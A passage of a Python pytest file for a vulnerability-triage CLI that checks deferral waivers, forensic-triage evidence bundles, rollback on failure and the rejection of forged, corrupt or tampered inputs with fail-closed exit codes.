            "rationale_summary = 'BOD-26-04: missing verified triage' "
            "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
        )

    def _write_dec_yaml(path: Path, fe: Optional[Dict[str, Any]]) -> DecisionsRegistry:
        entry: Dict[str, Any] = {
            "id": "dec-pr04-3day",
            "asset_id": "ast-edge-linux-01",
            "asset_pattern": "edge-api-01.prod.test",
            "cve_or_rule_id": "CVE-2024-3094",
            "status": "deferred",
            "rationale": "Temporary waiver pending change window",
            "owner": "secops@acme.test",
            "expires_at": future_exp,
            "assumptions": {"in_kev": True, "internet_facing": True},
        }
        if fe is not None:
            entry["forensic_evidence"] = fe
        buf = io.StringIO()
        YAML(typ="safe", pure=True).dump({"version": "v2", "decisions": [entry]}, buf)
        path.write_text(buf.getvalue(), encoding="utf-8")
        return DecisionsRegistry([entry])

    # Pillar 2 (Boundary): TriageDecisionPass aligns 3-day prefix matching ('3-day', '3-day + Forensic Triage', ' 3-DAY ')
    no_fe_reg = _write_dec_yaml(tmp_path / "dec_no_fe.yaml", None)
    for bucket_variant in ("3-day", "3-day + Forensic Triage", " 3-DAY "):
        st_v, _, state_v, _ = _reconcile_decision_registry(
            no_fe_reg,
            asset_context={"asset_id": "ast-edge-linux-01", "hostname": "edge-api-01.prod.test", "internet_facing": True},
            finding_facts={"primary_cve": "CVE-2024-3094", "cves": ["CVE-2024-3094"], "vuln_id": "f-3day-linux-01", "in_kev": True, "internet_facing": True},
            profile="bod-26-04",
            sla_bucket=bucket_variant,
            triage_runs_by_id={},
        )
        assert st_v == "deferred_invalidated"
        assert "forensic_triage_missing" in state_v["violated_predicates"]

    # Pillar 3 (Adversarial): DiffEngine + CLI `vpp diff --decisions` MUST reject missing FE, unregistered triage_id,
    # digest mismatch, wrong asset scope, and competing SUSPICIOUS runs.
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_no_fe = DiffEngine(ro_db, decisions_registry=no_fe_reg).compare("r-base", "r-target")
        assert len(rep_no_fe.invalidated_assumptions) == 1
        inv0 = rep_no_fe.invalidated_assumptions[0]
        assert inv0.decision_status == "deferred_invalidated"
        assert "forensic_triage_missing" in inv0.violated_predicates
        assert evaluate_fail_gate(rep_no_fe, "stale-assumption") == 2

    rc_no_fe = run_diff_command(
        get_args(
            [
                "diff",
                "--portable",
                "r-base",
                "r-target",
                "--db",
                str(db_path),
                "--decisions",
                str(tmp_path / "dec_no_fe.yaml"),
                "--fail-on",
                "stale-assumption",
            ]
        )
    )
    assert rc_no_fe == 2

    fe_yaml_path = tmp_path / "dec_with_fe.yaml"
    fe_reg = _write_dec_yaml(
        fe_yaml_path,
        {"triage_id": clean_tid, "manifest_sha256": clean_sha, "verdict": VERDICT_CLEAN},
    )

    # Unregistered triage_id -> stays deferred_invalidated with forensic_triage_unregistered
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_unreg = DiffEngine(ro_db, decisions_registry=fe_reg).compare("r-base", "r-target")
        assert len(rep_unreg.invalidated_assumptions) == 1
        assert rep_unreg.invalidated_assumptions[0].decision_status == "deferred_invalidated"
        assert "forensic_triage_unregistered" in rep_unreg.invalidated_assumptions[0].violated_predicates

    # Wrong digest in DB -> forensic_triage_digest_mismatch
    def _insert_tr(
        tid: str,
        rid: str,
        *,
        status: str,
        verdict: str,
        aids: List[str],
        fids: List[str],
        sha: str,
        ts: str,
    ) -> None:
        with VppDatabase(db_path, read_only=False) as rw_db:
            rw_db.execute(
                """
                INSERT OR REPLACE INTO triage_runs (
                    triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                    schema_version, status, verdict, selector_json,
                    target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                    routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                    manifest_json, bundle_path, ioc_hit_count, metadata_json
                ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
                """,
                [
                    tid,
                    rid,
                    None,
                    ts,
                    ts,
                    "TriagePlan@1.0",
                    status,
                    verdict,
                    "{}",
                    json.dumps(aids),
                    json.dumps(fids),
                    json.dumps(["linux_os_baseline"]),
                    "{}",
                    "sha256:" + "0" * 64,
                    sha,
                    json.dumps({"triage_id": tid, "run_id": rid}),
                    json.dumps({"triage_id": tid, "run_id": rid}),
                    None,
                    1 if verdict == VERDICT_SUSPICIOUS else 0,
                    "{}",
                ],
            )

    _insert_tr(
        clean_tid,
        "r-target",
        status="VERIFIED",
        verdict=VERDICT_CLEAN,
        aids=["ast-edge-linux-01"],
        fids=["f-3day-linux-01"],
        sha=wrong_sha,
        ts="2026-06-02T01:00:00Z",
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_bad_sha = DiffEngine(ro_db, decisions_registry=fe_reg).compare("r-base", "r-target")
        assert len(rep_bad_sha.invalidated_assumptions) == 1
        assert "forensic_triage_digest_mismatch" in rep_bad_sha.invalidated_assumptions[0].violated_predicates

    # Wrong asset_id scope in DB -> forensic_triage_scope_mismatch
    _insert_tr(
        clean_tid,
        "r-target",
        status="VERIFIED",
        verdict=VERDICT_CLEAN,
        aids=["ast-wrong-99"],
        fids=["f-3day-linux-01"],
        sha=clean_sha,
        ts="2026-06-02T01:00:00Z",
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_bad_scope = DiffEngine(ro_db, decisions_registry=fe_reg).compare("r-base", "r-target")
        assert len(rep_bad_scope.invalidated_assumptions) == 1
        assert "forensic_triage_scope_mismatch" in rep_bad_scope.invalidated_assumptions[0].violated_predicates

    # Pillar 1 (Happy Path): Matching VERIFIED CLEAN triage_runs row -> deferral valid & CLI exit 0
    _insert_tr(
        clean_tid,
        "r-target",
        status="VERIFIED",
        verdict=VERDICT_CLEAN,
        aids=["ast-edge-linux-01"],
        fids=["f-3day-linux-01"],
        sha=clean_sha,
        ts="2026-06-02T01:00:00Z",
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_ok = DiffEngine(ro_db, decisions_registry=fe_reg).compare("r-base", "r-target")
        assert rep_ok.invalidated_assumptions == []
        assert evaluate_fail_gate(rep_ok, "stale-assumption") == 0

    rc_ok = run_diff_command(
        get_args(
            [
                "diff",
                "--portable",
                "r-base",
                "r-target",
                "--db",
                str(db_path),
                "--decisions",
                str(fe_yaml_path),
                "--fail-on",
                "stale-assumption",
            ]
        )
    )
    assert rc_ok == 0

    # Competing SUSPICIOUS row on same run/asset/finding re-invalidates fail-closed
    _insert_tr(
        "trg_v1_deadbeef00000001",
        "r-target",
        status="PACKED",
        verdict=VERDICT_SUSPICIOUS,
        aids=["ast-edge-linux-01"],
        fids=["f-3day-linux-01"],
        sha=wrong_sha,
        ts="2026-06-02T00:30:00Z",
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        rep_susp = DiffEngine(ro_db, decisions_registry=fe_reg).compare("r-base", "r-target")
        assert len(rep_susp.invalidated_assumptions) == 1
        assert "forensic_triage_not_clean" in rep_susp.invalidated_assumptions[0].violated_predicates


def test_diff_forensic_coverage_isolated_by_target_run_and_corrupt_json_fails_closed(
    tmp_path: Path,
) -> None:
    """F-PR-04: Cross-run isolation, asset_id-bound Diff/MCP credit, and fail-closed corrupt assumed_state_json."""
    from vulnparse_pin.cli.subcommands.diff_assumptions import _re_evaluate_stored_triage_assumptions

    ws_dir = tmp_path / "ws_pr04_iso"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = ws_dir / "ws_iso.vpp.db"
    _seed_bod_workspace_db(db_path, run_id="r-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_path, run_id="r-target", created_at_utc="2026-06-02T00:00:00Z")

    def _put_tr(
        db: VppDatabase,
        tid: str,
        rid: str,
        *,
        status: str,
        verdict: str,
        aids: List[str],
        fids: List[str],
        sha: str,
        ts: str,
    ) -> None:
        db.execute(
            """
            INSERT OR REPLACE INTO triage_runs (
                triage_id, run_id, handoff_id, created_at_utc, updated_at_utc,
                schema_version, status, verdict, selector_json,
                target_asset_ids_json, target_finding_ids_json, playbook_ids_json,
                routing_trace_json, plan_sha256, manifest_sha256, plan_json,
                manifest_json, bundle_path, ioc_hit_count, metadata_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                tid,
                rid,
                None,
                ts,
                ts,
                "TriagePlan@1.0",
                status,
                verdict,
                "{}",
                json.dumps(aids),
                json.dumps(fids),
                json.dumps(["linux_os_baseline"]),
                "{}",
                "sha256:" + "0" * 64,
                sha,
                json.dumps({"triage_id": tid, "run_id": rid}),
                json.dumps({"triage_id": tid, "run_id": rid}),
                None,
                0,
                "{}",
            ],
        )

    sha_a = "sha256:" + "a" * 64
    sha_b = "sha256:" + "b" * 64
    disp = McpToolDispatcher(McpServerConfig(db_path=db_path, allow_write=False, workspace_root=ws_dir))

    with VppDatabase(db_path, read_only=False) as rw_db:
        # 1. CLEAN on r-base MUST NOT mask untriaged open 3-day finding on r-target
        _put_tr(
            rw_db,
            "trg_v1_1111111111111111",
            "r-base",
            status="VERIFIED",
            verdict=VERDICT_CLEAN,
            aids=["ast-edge-linux-01"],
            fids=["f-3day-linux-01"],
            sha=sha_a,
            ts="2026-06-01T01:00:00Z",
        )
        rep_untriaged = DiffEngine(rw_db).compare("r-base", "r-target")
        assert "f-3day-linux-01" in rep_untriaged.unverified_3day_finding_ids
        assert evaluate_fail_gate(rep_untriaged, "triage-unverified") == 2

        # 2. CLEAN on r-base + INCONCLUSIVE on r-target MUST still flag unverified
        _put_tr(
            rw_db,
            "trg_v1_2222222222222222",
            "r-target",
            status="PACKED",
            verdict=VERDICT_INCONCLUSIVE,
            aids=["ast-edge-linux-01"],
            fids=["f-3day-linux-01"],
            sha=sha_b,
            ts="2026-06-02T01:00:00Z",
        )
        rep_inc = DiffEngine(rw_db).compare("r-base", "r-target")
        assert "f-3day-linux-01" in rep_inc.unverified_3day_finding_ids
        assert evaluate_fail_gate(rep_inc, "triage-unverified") == 2

        # 3. CLEAN on r-target with WRONG target_asset_ids_json gets 0 credit in BOTH DiffEngine & MCP
        rw_db.execute("DELETE FROM triage_runs WHERE run_id = 'r-target'")
        _put_tr(
            rw_db,
            "trg_v1_3333333333333333",
            "r-target",
            status="VERIFIED",
            verdict=VERDICT_CLEAN,
            aids=["ast-wrong-asset-99"],
            fids=["f-3day-linux-01"],
            sha=sha_a,
            ts="2026-06-02T02:00:00Z",
        )
        rep_wrong_aid = DiffEngine(rw_db).compare("r-base", "r-target")
        assert "f-3day-linux-01" in rep_wrong_aid.unverified_3day_finding_ids

    mcp_wrong = disp.call_tool("vpp_list_triage_runs", {"run_id": "r-target"})
    assert mcp_wrong["isError"] is False
    assert mcp_wrong["structuredContent"]["verified_clean_3day_findings"] == 0
    assert mcp_wrong["structuredContent"]["unverified_3day_findings"] == 1

    # 4. Matching asset_id on r-target earns CLEAN credit in BOTH DiffEngine & MCP
    with VppDatabase(db_path, read_only=False) as rw_db:
        _put_tr(
            rw_db,
            "trg_v1_4444444444444444",
            "r-target",
            status="VERIFIED",
            verdict=VERDICT_CLEAN,
            aids=["ast-edge-linux-01"],
            fids=["f-3day-linux-01"],
            sha=sha_a,
            ts="2026-06-02T03:00:00Z",
        )
        rep_clean = DiffEngine(rw_db).compare("r-base", "r-target")
        assert rep_clean.unverified_3day_finding_ids == []
        assert evaluate_fail_gate(rep_clean, "triage-unverified") == 0

    mcp_ok = disp.call_tool("vpp_list_triage_runs", {"run_id": "r-target"})
    assert mcp_ok["isError"] is False
    assert mcp_ok["structuredContent"]["verified_clean_3day_findings"] == 1
    assert mcp_ok["structuredContent"]["unverified_3day_findings"] == 0

    # 5. Closed 3-day finding: r-base CLEAN credits closed finding, unless r-target has non-clean row
    db_closed = ws_dir / "ws_closed.vpp.db"
    _seed_bod_workspace_db(db_closed, run_id="c-base", created_at_utc="2026-06-01T00:00:00Z")
    _seed_bod_workspace_db(db_closed, run_id="c-target", created_at_utc="2026-06-02T00:00:00Z", finding_resolved=True)
    with VppDatabase(db_closed, read_only=False) as rw_db:
        _put_tr(
            rw_db,
            "trg_v1_5555555555555555",
            "c-base",
            status="VERIFIED",
            verdict=VERDICT_CLEAN,
            aids=["ast-edge-linux-01"],
            fids=["f-3day-linux-01"],
            sha=sha_a,
            ts="2026-06-01T01:00:00Z",
        )
        assert DiffEngine(rw_db).compare("c-base", "c-target").unverified_3day_finding_ids == []
        _put_tr(
            rw_db,
            "trg_v1_6666666666666666",
            "c-target",
            status="PACKED",
            verdict=VERDICT_INCONCLUSIVE,
            aids=["ast-edge-linux-01"],
            fids=["f-3day-linux-01"],
            sha=sha_b,
            ts="2026-06-02T01:00:00Z",
        )
        assert "f-3day-linux-01" in DiffEngine(rw_db).compare("c-base", "c-target").unverified_3day_finding_ids

    # 6. Malformed & non-dict assumed_state_json in diff_assumptions MUST fail-closed to *_invalidated
    for idx, corrupt_raw in enumerate(("{corrupt-json", "[1, 2, 3]", '{"assumed_state": "not-an-object"}')):
        with VppDatabase(db_path, read_only=False) as rw_db:
            rw_db.execute(
                "UPDATE triage_decisions SET decision_status = 'deferred_valid', "
                "decision_id = ?, assumed_state_json = ?, rationale_summary = 'pre' "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'",
                [f"dec-corrupt-{idx}", corrupt_raw],
            )
            _re_evaluate_stored_triage_assumptions(rw_db, "r-target", "r-target")
            row = rw_db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert row is not None and row[0] == "deferred_invalidated"
            parsed_state = json.loads(str(row[1]))
            assert "corrupt_assumed_state_json" in parsed_state["violated_predicates"]
            assert any("corrupt_assumed_state_json" in r for r in parsed_state["reasons"])
            # Idempotent on second re-evaluation (must not flip back to *_valid)
            _re_evaluate_stored_triage_assumptions(rw_db, "r-target", "r-target")
            row2 = rw_db.execute(
                "SELECT decision_status, assumed_state_json FROM triage_decisions "
                "WHERE run_id = 'r-target' AND finding_id = 'f-3day-linux-01'"
            ).fetchone()
            assert row2 is not None and row2[0] == "deferred_invalidated"
            assert "corrupt_assumed_state_json" in json.loads(str(row2[1]))["violated_predicates"]


def test_defer_rejects_out_of_scope_plan_cve_and_corrupt_db_fails_closed(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """F-PR-03 & F-PR-04: vpp defer intersects plan targets with manifest.scope and fails closed on corrupt/missing DB."""
    import vulnparse_pin.cli.commands as cli_cmds_mod
    import vulnparse_pin.cli.subcommands.defer_cmd as defer_cmd_mod

    monkeypatch.chdir(tmp_path)
    db_path = _seed_bod_workspace_db(tmp_path / "ws_defer_pr03.vpp.db", run_id="run-pr03")
    with VppDatabase(db_path, read_only=True) as ro_db:
        plan = build_triage_plan(ro_db, run_id="run-pr03")
    arts = _write_collected_artifacts_for_plan(plan, tmp_path / "arts_pr03", mode="clean")
    ev_dir = tmp_path / "ev_pr03"
    manifest = pack_triage_evidence(plan=plan, artifacts_source=arts, output_dir=ev_dir)

    # Inflate a copy of plan with an out-of-scope CVE & finding_id not present in manifest['scope']
    inflated_plan = json.loads(json.dumps(plan))
    inflated_plan["targets"][0]["cves"] = [*inflated_plan["targets"][0]["cves"], "CVE-2024-9999"]
    inflated_plan["targets"][0]["finding_ids"] = [*inflated_plan["targets"][0]["finding_ids"], "f-out-of-scope-99"]

    verify_calls = {"n": 0}

    def _fake_verify_inflated(*_a: Any, **_kw: Any) -> Dict[str, Any]:
        verify_calls["n"] += 1
        return {
            "integrity_ok": True,
            "verified": True,
            "verdict": VERDICT_CLEAN,
            "triage_id": manifest["triage_id"],
            "run_id": manifest["run_id"],
            "manifest": manifest,
            "plan": inflated_plan,
        }

    with monkeypatch.context() as mp:
        mp.setattr(cli_cmds_mod, "verify_triage_evidence_bundle", _fake_verify_inflated)
        mp.setattr(defer_cmd_mod, "verify_triage_evidence_bundle", _fake_verify_inflated)

        # Out-of-scope CVE present in inflated plan but NOT in manifest.scope.cves -> MUST fail closed (exit 2)
        out_cve_frag = tmp_path / "out_cve.yaml"
        with pytest.raises(VppError) as exc_cve:
            run_defer_command(
                get_args(
                    [
                        "defer",
                        "--portable",
                        "--asset",
                        "edge-api-01.prod.test",
                        "--id",
                        "CVE-2024-9999",
                        "--status",
                        "deferred",
                        "--rationale",
                        "Inflated plan CVE attempt",
                        "--owner",
                        "secops@acme.test",
                        "--output-fragment",
                        str(out_cve_frag),
                        "--triage-manifest",
                        str(ev_dir),
                    ]
                )
            )
        assert exc_cve.value.exit_code == 2
        assert not out_cve_frag.exists()

        # Out-of-scope non-CVE finding_id present in inflated plan but NOT in manifest.scope.finding_ids -> MUST fail closed
        out_fid_frag = tmp_path / "out_fid.yaml"
        with pytest.raises(VppError) as exc_fid:
            run_defer_command(
                get_args(
                    [
                        "defer",
                        "--portable",
                        "--asset",
                        "edge-api-01.prod.test",
                        "--id",
                        "f-out-of-scope-99",
                        "--status",
                        "deferred",
                        "--rationale",
                        "Inflated plan finding attempt",
                        "--owner",
                        "secops@acme.test",
                        "--output-fragment",
                        str(out_fid_frag),
                        "--triage-manifest",
                        str(ev_dir),
                    ]
                )
            )
        assert exc_fid.value.exit_code == 2
        assert not out_fid_frag.exists()
    assert verify_calls["n"] == 2

    # Happy path: DB-less --fragment-dir workflow without --db / --run-id still succeeds for in-scope CVE
    frag_dir = tmp_path / "frags_ok.d"
    assert (
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Verified in-scope waiver",
                    "--owner",
                    "secops@acme.test",
                    "--fragment-dir",
                    str(frag_dir),
                    "--triage-manifest",
                    str(ev_dir),
                ]
            )
        )
        == 0
    )
    assert len(list(frag_dir.glob("*.yaml"))) == 1

    # Corrupt DuckDB file -> MUST fail closed with VppError(exit_code=2), never silently swallow
    corrupt_db = tmp_path / "corrupt.vpp.db"
    corrupt_db.write_bytes(b"NOT_A_VALID_DUCKDB_FILE_0000")
    dec_file = tmp_path / "decisions.yaml"
    with pytest.raises(VppError) as exc_corrupt:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Corrupt DB check",
                    "--owner",
                    "secops@acme.test",
                    "--decisions",
                    str(dec_file),
                    "--db",
                    str(corrupt_db),
                    "--triage-manifest",
                    str(ev_dir),
                ]
            )
        )
    assert exc_corrupt.value.exit_code == 2
    assert "Failed to query DuckDB" in str(exc_corrupt.value)
    assert not dec_file.exists()

    # Nonexistent explicit non-default --db -> MUST fail closed with exit_code=2
    missing_db = tmp_path / "missing_custom.vpp.db"
    with pytest.raises(VppError) as exc_missing:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Missing DB check",
                    "--owner",
                    "secops@acme.test",
                    "--decisions",
                    str(dec_file),
                    "--db",
                    str(missing_db),
                    "--triage-manifest",
                    str(ev_dir),
                ]
            )
        )
    assert exc_missing.value.exit_code == 2
    assert "does not exist" in str(exc_missing.value)

    # Missing default .vpp.db with explicit --run-id -> MUST fail closed with exit_code=2
    with pytest.raises(VppError) as exc_missing_rid:
        run_defer_command(
            get_args(
                [
                    "defer",
                    "--portable",
                    "--asset",
                    "edge-api-01.prod.test",
                    "--id",
                    "CVE-2024-3094",
                    "--status",
                    "deferred",
                    "--rationale",
                    "Missing default DB with run-id",
                    "--owner",
                    "secops@acme.test",
                    "--decisions",
                    str(dec_file),
                    "--db",
                    ".vpp.db",
                    "--run-id",
                    "run-pr03",
                    "--triage-manifest",
                    str(ev_dir),
                ]
            )
        )
    assert exc_missing_rid.value.exit_code == 2
    assert "does not exist" in str(exc_missing_rid.value)


def test_cli_pack_rollback_on_emit_failure_and_verify_fail_closed_on_unwritable_db(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """F-PR-01, F-PR-07 & F-PR-08: Pack rollback on emit failure, verify backfill + fail-closed DB, .tar verify, MCP hardlink refusal."""
    import tarfile

    import vulnparse_pin.cli.commands as cli_cmds_mod
    import vulnparse_pin.cli.subcommands.triage_pack_verify_cmd as tpv_mod
    from vulnparse_pin.io.pfhandler import FilePathError

    monkeypatch.chdir(tmp_path)
    ws_dir = tmp_path / "ws_pr07"
    ws_dir.mkdir(parents=True, exist_ok=True)
    db_path = _seed_bod_workspace_db(ws_dir / "ws_pr07.vpp.db", run_id="run-pr07", include_second_asset=True)

    # Add a second 3-day finding on the second asset (ast-internal-02) so pack emits 2 fragments
    with VppDatabase(db_path, read_only=False) as rw_db:
        rw_db.execute(
            """
            INSERT OR REPLACE INTO findings (
                run_id, finding_id, asset_id, scoring_track, primary_cve,
                cves_json, cwes_json, title, description, solution, affected_port,
                protocol, service_name, location_uri, package_purl, scanner_severity,
                detection_mode, signal_reliability, source_format
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-pr07",
                "f-3day-linux-02",
                "ast-internal-02",
                "cve_threat",
                "CVE-2024-38077",
                json.dumps(["CVE-2024-38077"]),
                json.dumps(["CWE-787"]),
                "Second Edge RCE",
                "Second 3-day KEV finding",
                "Patch service",
                443,
                "tcp",
                "https",
                "https://internal-db-02.corp.test/",
                "pkg:deb/debian/openssl@3.0.11",
                "Critical",
                "credentialed_host",
                1.0,
                "nessus",
            ],
        )
        rw_db.execute(
            "INSERT OR IGNORE INTO finding_cves (run_id, finding_id, cve_id) VALUES (?, ?, ?)",
            ["run-pr07", "f-3day-linux-02", "CVE-2024-38077"],
        )
        rw_db.execute(
            """
            INSERT OR REPLACE INTO scores (
                run_id, finding_id, asset_id, scoring_track,
                raw_risk_score, operational_score, risk_band, score_trace_json
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-pr07",
                "f-3day-linux-02",
                "ast-internal-02",
                "cve_threat",
                9.5,
                9.6,
                "Critical",
                json.dumps({"cvss_score": 9.8, "epss_score": 0.9, "in_kev": True, "primary_cve": "CVE-2024-38077"}),
            ],
        )
        rw_db.execute(
            """
            INSERT OR REPLACE INTO triage_decisions (
                run_id, finding_id, asset_id, profile, priority_tier, oal_compat,
                ssvc_action, sla_bucket, sla_days, decision_status, assumed_state_json,
                rationale_summary
            ) VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """,
            [
                "run-pr07",
                "f-3day-linux-02",
                "ast-internal-02",
                "bod-26-04",
                "P1",
                "OAL-1",
                "Act",
                "3-day + Forensic Triage",
                3,
                "active",
                "{}",
                "BOD 26-04 3-day forensic triage required",
            ],
        )

    # 1. Generate recorded plan, then fail on fragment #2 during `vpp triage pack` -> full DB + FS + partial-fragment rollback
    plan_dir_rb = ws_dir / "plan_rb"
    assert (
        run_triage_command(
            get_args(["triage", "plan", "--portable", "--db", str(db_path), "--output-dir", str(plan_dir_rb)])
        )
        == 0
    )
    plan_rb = json.loads((plan_dir_rb / "triage_plan.json").read_text(encoding="utf-8"))
    assert len(plan_rb["targets"]) == 2
    arts_rb = _write_collected_artifacts_for_plan(plan_rb, ws_dir / "arts_rb", mode="clean")
    with VppDatabase(db_path, read_only=True) as ro_db:
        ledger_before = int(
            ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = 'run-pr07'").fetchone()[0]
        )

    orig_write_frag = cli_cmds_mod.write_decision_fragment
    write_calls = {"n": 0}

    def _fail_on_second_frag(*a: Any, **kw: Any) -> Any:
        write_calls["n"] += 1
        if write_calls["n"] >= 2:
            raise OSError("simulated disk full on fragment 2")
        return orig_write_frag(*a, **kw)

    rb_out_dir = ws_dir / "ev_rb_out"
    rb_archive = ws_dir / "ev_rb_out.tar.gz"
    rb_frags_dir = ws_dir / "rb_frags.d"
    with monkeypatch.context() as mp:
        mp.setattr(cli_cmds_mod, "write_decision_fragment", _fail_on_second_frag)
        mp.setattr(tpv_mod, "write_decision_fragment", _fail_on_second_frag)
        with pytest.raises(VppError) as exc_rb:
            run_triage_command(
                get_args(
                    [
                        "triage",
                        "pack",
                        "--portable",
                        "--plan",
                        str(plan_dir_rb / "triage_plan.json"),
                        "--db",
                        str(db_path),
                        "--artifacts-dir",
                        str(arts_rb),
                        "--output-dir",
                        str(rb_out_dir),
                        "--archive",
                        str(rb_archive),
                        "--emit-decision-fragment",
                        str(rb_frags_dir),
                    ]
                )
            )
    assert exc_rb.value.exit_code == 1
    assert write_calls["n"] == 2
    assert not rb_out_dir.exists()
    assert not rb_archive.exists()
    assert not rb_frags_dir.exists()
    with VppDatabase(db_path, read_only=True) as ro_db:
        row_rb = get_triage_run(ro_db, triage_id=plan_rb["triage_id"], run_id="run-pr07")
        assert row_rb is not None
        assert row_rb["status"] == "PLANNED"
        assert row_rb["verdict"] is None
        assert row_rb["manifest_sha256"] is None
        ledger_after = int(
            ro_db.execute("SELECT COUNT(*) FROM ledger_events WHERE run_id = 'run-pr07'").fetchone()[0]
        )
        assert ledger_after == ledger_before

    # 2. Plan with --no-record -> pack without --db -> `vpp triage verify --db` backfills verified row!
    plan_dir_nr = ws_dir / "plan_norecord"
    assert (
        run_triage_command(
            get_args(
                [
                    "triage",
                    "plan",
                    "--portable",
                    "--db",
                    str(db_path),
                    "--no-record",
                    "--cve",
                    "CVE-2024-3094",
                    "--output-dir",
                    str(plan_dir_nr),
                ]
            )
        )
        == 0
    )
    plan_nr = json.loads((plan_dir_nr / "triage_plan.json").read_text(encoding="utf-8"))
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert get_triage_run(ro_db, triage_id=plan_nr["triage_id"], run_id="run-pr07") is None

    arts_nr = _write_collected_artifacts_for_plan(plan_nr, ws_dir / "arts_nr", mode="clean")
    ev_nr = ws_dir / "ev_norecord"
    assert (
        run_triage_command(
            get_args(
                [
                    "triage",
                    "pack",
                    "--portable",
                    "--plan",
                    str(plan_dir_nr / "triage_plan.json"),
                    "--artifacts-dir",
                    str(arts_nr),
                    "--output-dir",
                    str(ev_nr),
                ]
            )
        )
        == 0
    )
    assert (
        run_triage_command(
            get_args(["triage", "verify", "--portable", str(ev_nr), "--db", str(db_path)])
        )
        == 0
    )
    with VppDatabase(db_path, read_only=True) as ro_db:
        bf_row = get_triage_run(ro_db, triage_id=plan_nr["triage_id"], run_id="run-pr07")
        assert bf_row is not None
        assert bf_row["status"] == "VERIFIED"
        assert bf_row["verdict"] == VERDICT_CLEAN

    # 3. Unwritable DB on `vpp triage verify --db` MUST fail closed with VppError(exit_code=1) (never [OK] exit 0)
    with monkeypatch.context() as mp:
        mp.setattr(cli_cmds_mod, "_is_db_path_writable", lambda _p: False)
        mp.setattr(tpv_mod, "_is_db_path_writable", lambda _p: False)
        with pytest.raises(VppError) as exc_ro:
            run_triage_command(
                get_args(["triage", "verify", "--portable", str(ev_nr), "--db", str(db_path)])
            )
    assert exc_ro.value.exit_code == 1

    # 4. Backfill refusal when forged bundle references nonexistent run_id OR nonexistent (asset_id, finding_id)
    forged_plan = json.loads(json.dumps(plan_nr))
    forged_plan["triage_id"] = "trg_v1_f000000000000001"
    forged_plan["run_id"] = "run-does-not-exist"
    forged_ev = ws_dir / "ev_forged_run"
    pack_triage_evidence(plan=forged_plan, artifacts_source=arts_nr, output_dir=forged_ev)
    with pytest.raises(VppError) as exc_forged:
        run_triage_command(
            get_args(["triage", "verify", "--portable", str(forged_ev), "--db", str(db_path)])
        )
    assert exc_forged.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert get_triage_run(ro_db, triage_id="trg_v1_f000000000000001") is None

    forged_fid_plan = json.loads(json.dumps(plan_nr))
    forged_fid_plan["triage_id"] = "trg_v1_f000000000000002"
    forged_fid_plan["targets"][0]["finding_ids"] = ["f-nonexistent-999"]
    forged_fid_plan["target_finding_ids"] = ["f-nonexistent-999"]
    forged_fid_ev = ws_dir / "ev_forged_fid"
    pack_triage_evidence(plan=forged_fid_plan, artifacts_source=arts_nr, output_dir=forged_fid_ev)
    with pytest.raises(VppError) as exc_forged_fid:
        run_triage_command(
            get_args(["triage", "verify", "--portable", str(forged_fid_ev), "--db", str(db_path)])
        )
    assert exc_forged_fid.value.exit_code == 1
    with VppDatabase(db_path, read_only=True) as ro_db:
        assert get_triage_run(ro_db, triage_id="trg_v1_f000000000000002") is None

    # 5. F-PR-08: Standalone uncompressed `.tar` archive verified cleanly via top-level `vpp verify`
    ev_tar = ws_dir / "ev_standalone.tar"
    with tarfile.open(ev_tar, "w") as tf:
        for p_item in sorted(ev_nr.rglob("*")):
            if p_item.is_file():
                tf.add(p_item, arcname=p_item.relative_to(ev_nr).as_posix())
    capsys.readouterr()
    assert run_verify_command(get_args(["verify", "--portable", str(ev_tar)])) == 0
    assert "[OK] TriageEvidenceManifest verified:" in capsys.readouterr().out

    # Tampered `.tar` fails closed with exit 1
    tampered_tar = ws_dir / "ev_tampered.tar"
    with tarfile.open(tampered_tar, "w") as tf:
        for p_item in sorted(ev_nr.rglob("*")):
            if p_item.is_file():
                rel = p_item.relative_to(ev_nr).as_posix()
                data = b"tampered!\n" if rel == "TRIAGE_REPORT.md" else p_item.read_bytes()
                ti = tarfile.TarInfo(name=rel)
                ti.size = len(data)
                tf.addfile(ti, io.BytesIO(data))
